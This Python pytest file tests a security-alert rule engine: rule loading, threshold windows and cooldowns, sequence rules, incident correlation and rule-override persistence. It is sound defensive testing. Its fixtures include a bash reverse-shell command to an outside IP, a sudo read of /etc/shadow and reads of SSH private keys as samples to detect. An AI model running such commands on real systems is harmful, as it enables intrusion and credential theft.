"""二期规则引擎单元测试：规则加载、四类检测语义、关联引擎、规则仓储用户覆盖保留。

全部时间基于事件自带 timestamp（UTC），不依赖系统墙钟。
"""

from __future__ import annotations

import copy
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
from sqlalchemy.orm import Session

from app.core.database import create_db_engine, init_db
from app.domain.models import NormalizedEvent
from app.engine.correlator import IncidentCorrelator
from app.engine.rule_engine import RuleEngine
from app.engine.rule_loader import RuleDefinition, load_rules_from_dir
from app.repositories.rule_repo import RuleRepository

RULES_DIR = Path(__file__).resolve().parents[2] / "backend" / "rules"

EXPECTED_RULE_IDS = {
    "ANDR-001",
    "CORR-001",
    "CORR-002",
    "PRIV-001",
    "PRIV-002",
    "PRIV-003",
    "PRIV-004",
    "PRIV-005",
    "SEC-001",
    "SEC-002",
    "SEC-003",
    "SEC-004",
    "SEC-005",
}

T0 = datetime(2026, 12, 1, 2, 0, 0, tzinfo=timezone.utc)


def _event(**overrides) -> NormalizedEvent:
    data: dict = {
        "batch_id": "batch_unit",
        "timestamp": T0,
        "source_type": "auth",
        "host": "ubuntu-soc",
        "action": "auth_failed",
        "resource_type": "host",
    }
    data.update(overrides)
    return NormalizedEvent(**data)


@pytest.fixture(scope="module")
def all_rules() -> list[RuleDefinition]:
    return load_rules_from_dir(RULES_DIR)


def _rule(rules: list[RuleDefinition], rule_id: str) -> RuleDefinition:
    return copy.deepcopy(next(item for item in rules if item.id == rule_id))


def _engine(rules: list[RuleDefinition], *rule_ids: str) -> RuleEngine:
    return RuleEngine([_rule(rules, rule_id) for rule_id in rule_ids])


def _hit_rule_ids(alerts) -> set[str]:
    return {alert.rule_id for alert in alerts}


# ---------------------------------------------------------------------------
# 1. 规则加载
# ---------------------------------------------------------------------------


def test_load_all_rules_with_unique_ids(all_rules: list[RuleDefinition]) -> None:
    assert len(all_rules) == 13
    assert {rule.id for rule in all_rules} == EXPECTED_RULE_IDS
    assert len({rule.id for rule in all_rules}) == len(all_rules)


# ---------------------------------------------------------------------------
# 2. single 规则：PRIV-001 / SEC-003 / SEC-004 / PRIV-005
# ---------------------------------------------------------------------------


def test_priv001_hits_id_rsa_and_whitelists_sshd_host_key(all_rules) -> None:
    engine = _engine(all_rules, "PRIV-001")
    alerts = engine.evaluate_event(
        _event(
            source_type="auditd",
            action="file_read",
            outcome="success",
            resource_type="file",
            resource_target="/home/alice/.ssh/id_rsa",
            actor_process="python3",
            actor_pid=4321,
            actor_user="alice",
        )
    )
    assert _hit_rule_ids(alerts) == {"PRIV-001"}

    # 白名单：sshd 读取主机密钥不得告警
    alerts = engine.evaluate_event(
        _event(
            source_type="auditd",
            action="file_read",
            outcome="success",
            resource_type="file",
            resource_target="/etc/ssh/ssh_host_ed25519_key",
            actor_process="sshd",
        )
    )
    assert alerts == []


def test_sec003_hits_sudo_shadow_and_excludes_apt_update(all_rules) -> None:
    engine = _engine(all_rules, "SEC-003")
    alerts = engine.evaluate_event(
        _event(
            action="privilege_escalation",
            outcome="success",
            resource_type="file",
            resource_target="cat /etc/shadow",
            actor_process="sudo",
            actor_user="alice",
        )
    )
    assert _hit_rule_ids(alerts) == {"SEC-003"}

    alerts = engine.evaluate_event(
        _event(
            action="privilege_escalation",
            outcome="success",
            resource_type="process",
            resource_target="apt update",
            actor_process="sudo",
        )
    )
    assert alerts == []


def test_sec004_hits_reverse_shell(all_rules) -> None:
    engine = _engine(all_rules, "SEC-004")
    alerts = engine.evaluate_event(
        _event(
            source_type="syslog",
            action="process_exec",
            outcome="success",
            resource_type="process",
            resource_target="bash -i >& /dev/tcp/185.220.101.45/4444 0>&1",
            actor_process="nc",
            actor_user="www-data",
        )
    )
    assert _hit_rule_ids(alerts) == {"SEC-004"}


def test_priv005_only_night_hours_and_no_tty(all_rules) -> None:
    engine = _engine(all_rules, "PRIV-005")
    common = dict(
        source_type="auditd",
        action="file_read",
        outcome="success",
        resource_type="file",
        resource_target="/home/bob/Documents/diary.txt",
        actor_process="media-syncd",
        metadata={"tty": "(none)"},
    )
    # UTC 02:30 命中
    assert _hit_rule_ids(
        engine.evaluate_event(_event(timestamp=T0.replace(hour=2, minute=30), **common))
    ) == {"PRIV-005"}
    # 白天（UTC 09:00）不命中
    assert engine.evaluate_event(_event(timestamp=T0.replace(hour=9), **common)) == []
    # 凌晨但有终端会话（tty=pts/1）不命中
    assert (
        engine.evaluate_event(
            _event(
                timestamp=T0.replace(hour=3),
                **{**common, "metadata": {"tty": "pts/1"}},
            )
        )
        == []
    )


# ---------------------------------------------------------------------------
# 3. threshold 规则：SEC-001 / PRIV-004 滑动窗口与冷却
# ---------------------------------------------------------------------------


def _auth_failures(count: int, *, start: datetime, step_seconds: int, ip: str = "1.2.3.4"):
    return [
        _event(
            timestamp=start + timedelta(seconds=index * step_seconds),
            action="auth_failed",
            outcome="failure",
            source_ip=ip,
            actor_user="alice",
            event_id=f"evt_fail_{ip}_{index}",
        )
        for index in range(count)
    ]


def test_sec001_threshold_triggers_on_5th_within_window(all_rules) -> None:
    engine = _engine(all_rules, "SEC-001")
    events = _auth_failures(4, start=T0, step_seconds=10)
    for event in events:
        assert engine.evaluate_event(event) == []
    alerts = engine.evaluate_event(events[0].model_copy(update={"timestamp": T0 + timedelta(seconds=40)}))
    assert _hit_rule_ids(alerts) == {"SEC-001"}
    assert alerts[0].detail["count"] == 5


def test_sec001_across_window_boundary_does_not_trigger(all_rules) -> None:
    engine = _engine(all_rules, "SEC-001")
    # 第 1 条在 t0，第 5 条在 t0+301s：滑动窗口剪枝后窗口内只剩 4 条
    timestamps = [
        T0,
        T0 + timedelta(seconds=75),
        T0 + timedelta(seconds=150),
        T0 + timedelta(seconds=225),
        T0 + timedelta(seconds=301),
    ]
    alerts: list = []
    for index, stamp in enumerate(timestamps):
        alerts.extend(
            engine.evaluate_event(
                _event(timestamp=stamp, action="auth_failed", outcome="failure", source_ip="9.9.9.9")
            )
        )
    assert alerts == []


def test_sec001_cooldown_suppresses_second_trigger(all_rules) -> None:
    engine = _engine(all_rules, "SEC-001")
    first_wave = _auth_failures(5, start=T0, step_seconds=10)
    alerts = engine.evaluate_batch(first_wave)
    assert _hit_rule_ids(alerts) == {"SEC-001"}

    # 冷却期（300s）内再来一波 5 次失败：只累积、压告警
    # 不换引擎、不 reset，模拟流式评估的延续
    second_wave = _auth_failures(5, start=T0 + timedelta(seconds=60), step_seconds=10, ip="1.2.3.4")
    suppressed: list = []
    for event in second_wave:
        suppressed.extend(engine.evaluate_event(event))
    assert suppressed == []


def test_priv004_documents_burst_within_60s(all_rules) -> None:
    engine = _engine(all_rules, "PRIV-004")
    events = [
        _event(
            timestamp=T0 + timedelta(seconds=index * 10),
            source_type="auditd",
            action="file_read",
            outcome="success",
            resource_type="file",
            resource_target=f"/home/alice/Documents/file_{index}.txt",
            actor_process="python3",
            event_id=f"evt_doc_{index}",
        )
        for index in range(4)
    ]
    for event in events:
        assert engine.evaluate_event(event) == []
    alerts = engine.evaluate_event(
        _event(
            timestamp=T0 + timedelta(seconds=50),
            source_type="auditd",
            action="file_read",
            outcome="success",
            resource_type="file",
            resource_target="/home/alice/Documents/file_4.txt",
            actor_process="python3",
            event_id="evt_doc_4",
        )
    )
    assert _hit_rule_ids(alerts) == {"PRIV-004"}
    assert alerts[0].detail["count"] == 5


# ---------------------------------------------------------------------------
# 4. sequence 规则：SEC-002 依赖 SEC-001 前置触发
# ---------------------------------------------------------------------------


def test_sec002_requires_prior_sec001_on_same_ip(all_rules) -> None:
    engine = _engine(all_rules, "SEC-001", "SEC-002")

    # 单独一次登录成功（无任何爆破记录）不触发
    success_alone = engine.evaluate_event(
        _event(timestamp=T0, action="auth_success", outcome="success", source_ip="5.5.5.5")
    )
    assert success_alone == []

    # 同 IP 爆破触发 SEC-001 后，600s 内登录成功 → SEC-002
    alerts = engine.evaluate_batch(_auth_failures(5, start=T0 + timedelta(seconds=10), step_seconds=10, ip="185.220.101.45"))
    assert _hit_rule_ids(alerts) == {"SEC-001"}
    alerts = engine.evaluate_event(
        _event(
            timestamp=T0 + timedelta(seconds=120),
            action="auth_success",
            outcome="success",
            source_ip="185.220.101.45",
            actor_user="alice",
        )
    )
    assert _hit_rule_ids(alerts) == {"SEC-002"}
    assert alerts[0].detail["precondition_rule_id"] == "SEC-001"

    # 其他 IP 的登录成功不因别的 IP 被爆破而触发
    assert (
        engine.evaluate_event(
            _event(
                timestamp=T0 + timedelta(seconds=130),
                action="auth_success",
                outcome="success",
                source_ip="7.7.7.7",
            )
        )
        == []
    )


# ---------------------------------------------------------------------------
# 5. 关联引擎：IncidentCorrelator 阶段数门禁
# ---------------------------------------------------------------------------


def test_correlator_produces_incident_with_two_stages(all_rules) -> None:
    engine = _engine(all_rules, "SEC-001", "PRIV-001")
    alerts = engine.evaluate_batch(_auth_failures(5, start=T0, step_seconds=10))
    alerts += engine.evaluate_event(
        _event(
            timestamp=T0 + timedelta(seconds=120),
            source_type="auditd",
            action="file_read",
            outcome="success",
            resource_type="file",
            resource_target="/home/alice/.ssh/id_rsa",
            actor_process="python3",
        )
    )
    correlator = IncidentCorrelator([_rule(all_rules, "CORR-001")])
    incidents = correlator.correlate(alerts)
    assert len(incidents) == 1
    incident = incidents[0]
    assert incident.rule_id == "CORR-001"
    assert incident.severity == "critical"
    assert set(incident.stages) == {"initial_access", "privacy_collection"}
    assert set(incident.alert_ids) == {alert.alert_id for alert in alerts}


def test_correlator_no_incident_with_single_stage(all_rules) -> None:
    engine = _engine(all_rules, "SEC-001", "SEC-002")
    alerts = engine.evaluate_batch(_auth_failures(5, start=T0, step_seconds=10))
    alerts += engine.evaluate_event(
        _event(
            timestamp=T0 + timedelta(seconds=60),
            action="auth_success",
            outcome="success",
            source_ip="1.2.3.4",
        )
    )
    assert _hit_rule_ids(alerts) == {"SEC-001", "SEC-002"}
    correlator = IncidentCorrelator([_rule(all_rules, "CORR-001")])
    # SEC-001 与 SEC-002 同属 initial_access 阶段，仅 1 个阶段不产出 Incident
    assert correlator.correlate(alerts) == []


# ---------------------------------------------------------------------------
# 6. RuleRepository：preserve_user_overrides 保留用户启停与阈值覆盖
# ---------------------------------------------------------------------------


@pytest.fixture
def db_session(tmp_path: Path):
    engine = create_db_engine(f"sqlite:///{tmp_path / 'rules.db'}")
    init_db(engine)
    with Session(engine) as session:
        yield session
    engine.dispose()


def test_upsert_preserves_user_overrides(db_session: Session, all_rules) -> None:
    repo = RuleRepository(db_session)
    assert repo.upsert_from_definitions(all_rules, preserve_user_overrides=True) == 13
    db_session.commit()

    # 模拟前端用户操作：停用 PRIV-005 并降为 low；把 SEC-001 阈值改为 9、窗口改为 120
    repo.update_rule("PRIV-005", enabled=False, severity="low")
    repo.update_rule("SEC-001", config_patch={"threshold": 9, "window_seconds": 120})
    db_session.commit()

    # 服务重启重新同步 YAML（全新加载的默认值：enabled=True / threshold=5 / window=300）
    fresh_rules = load_rules_from_dir(RULES_DIR)
    assert repo.upsert_from_definitions(fresh_rules, preserve_user_overrides=True) == 13
    db_session.commit()
    db_session.expire_all()

    priv005 = repo.get("PRIV-005")
    assert priv005 is not None and priv005.enabled is False
    assert priv005.severity == "low"

    sec001 = repo.get("SEC-001")
    assert sec001 is not None
    assert sec001.config_json["threshold"] == 9
    assert sec001.config_json["window_seconds"] == 120
    assert sec001.config_json["cooldown_seconds"] == 300  # 未覆盖项回落 YAML 默认


def test_upsert_without_preserve_resets_to_yaml(db_session: Session, all_rules) -> None:
    repo = RuleRepository(db_session)
    repo.upsert_from_definitions(all_rules, preserve_user_overrides=True)
    repo.update_rule("SEC-004", enabled=False, config_patch={"threshold": 99})
    db_session.commit()

    repo.upsert_from_definitions(all_rules, preserve_user_overrides=False)
    db_session.commit()
    db_session.expire_all()

    sec004 = repo.get("SEC-004")
    assert sec004 is not None and sec004.enabled is True
    assert sec004.config_json.get("threshold") is None  # SEC-004 为 single 规则，YAML 无阈值
